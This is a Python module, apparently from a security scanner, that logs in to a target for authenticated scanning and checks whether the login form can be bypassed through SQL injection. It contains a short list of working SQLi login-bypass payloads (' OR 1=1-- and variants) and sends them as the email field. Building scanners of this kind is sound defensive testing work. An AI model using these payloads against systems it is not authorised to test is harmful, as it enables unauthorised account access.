"""Logs in to a target so the scanner can test authenticated pages, and checks
whether the login form can be bypassed with SQL logic instead of a password.

The login runs through the gateway like everything else; the configured login
endpoint is pre-authorized because supplying credentials is explicit consent.
"""

import json
import secrets
from collections.abc import Callable
from typing import Any

from .active import ActiveCheck
from .config import Auth
from .gateway import Gateway, PolicyViolation, Result, TargetError
from .redact import redact_url

Emit = Callable[[dict[str, Any]], None]

AUTH_BYPASS = ActiveCheck(
    "auth-bypass", "SQLi login bypass", "critical", "CWE-89",
    "Sends SQL logic in the login form instead of a password and checks whether the "
    "server still returns a valid session.",
)
_PAYLOADS = ["' OR 1=1--", "' OR '1'='1", "' OR 1=1-- -", "') OR ('1'='1", "' OR 1=1#"]


def _dig(data: Any, path: str) -> Any:
    for key in path.split("."):
        if not isinstance(data, dict):
            return None
        data = data.get(key)
    return data


class Authenticator:
    def __init__(self, auth: Auth, emit: Emit = lambda _: None) -> None:
        self.auth = auth
        self.emit = emit
        self.account: str | None = None

    def _fill(self, template: str, email: str, password: str) -> bytes:
        return template.replace("<EMAIL>", email).replace("<PASSWORD>", password).encode()

    async def _post(self, gateway: Gateway, url: str, body: bytes) -> Result | None:
        try:
            return await gateway.request("POST", url, headers={"Content-Type": self.auth.content_type}, body=body)
        except (PolicyViolation, TargetError):
            return None

    async def _login_attempt(self, gateway: Gateway, email: str, password: str) -> str | None:
        """Return the token from one login attempt, or None."""
        body = self._fill(self.auth.login_body, email, password)
        result = await self._post(gateway, self.auth.login_url, body)
        if result is None or result.status >= 400:
            return None
        try:
            token = _dig(json.loads(result.text), self.auth.token_json_path)
        except ValueError:
            return None
        return token if isinstance(token, str) and token else None

    async def login(self, gateway: Gateway) -> bool:
        """Register (if configured) then log in, and attach the token to the session."""
        gateway.preauthorize("POST", self.auth.login_url)
        if self.auth.register_url:
            gateway.preauthorize("POST", self.auth.register_url)
            await self._post(gateway, self.auth.register_url,
                             self._fill(self.auth.register_body, self.auth.email, self.auth.password))
            # Registration may fail because the account already exists; that is fine.
        token = await self._login_attempt(gateway, self.auth.email, self.auth.password)
        if not token:
            self.emit({"type": "auth", "status": "failed", "account": self.auth.email})
            self.emit({"type": "log", "level": "warning",
                       "message": f"Login failed for {self.auth.email}; continuing unauthenticated"})
            return False
        gateway.set_auth_header(self.auth.header, self.auth.header_value.format(token=token), self.auth.login_url)
        self.account = self.auth.email
        self.emit({"type": "auth", "status": "authenticated", "account": self.auth.email})
        self.emit({"type": "log", "level": "info", "message": f"Logged in as {self.auth.email}"})
        return True

    async def test_login_bypass(self, gateway: Gateway) -> dict[str, Any]:
        """Try to log in with SQL logic and no valid password."""
        gateway.preauthorize("POST", self.auth.login_url)
        examples: list[dict[str, str]] = []
        # Control: a random account with a wrong password must NOT return a token,
        # otherwise the endpoint is not a reliable signal and we skip to avoid a false positive.
        control = await self._login_attempt(gateway, f"nouser-{secrets.token_hex(6)}@invalid.test", secrets.token_hex(8))
        if control is None:
            for payload in _PAYLOADS:
                token = await self._login_attempt(gateway, payload, "x")
                if token:
                    self.emit({"type": "log", "level": "finding",
                               "message": f"SQLi login bypass: `{payload}` returned a session token"})
                    examples.append({"url": redact_url(self.auth.login_url),
                                     "evidence": f"email `{payload}` with a wrong password returned a valid session token",
                                     "confidence": "high"})
                    break
        status = "fail" if examples else "pass"
        return {**AUTH_BYPASS.catalog(), "tested": 1, "failed": len(examples), "status": status, "examples": examples}
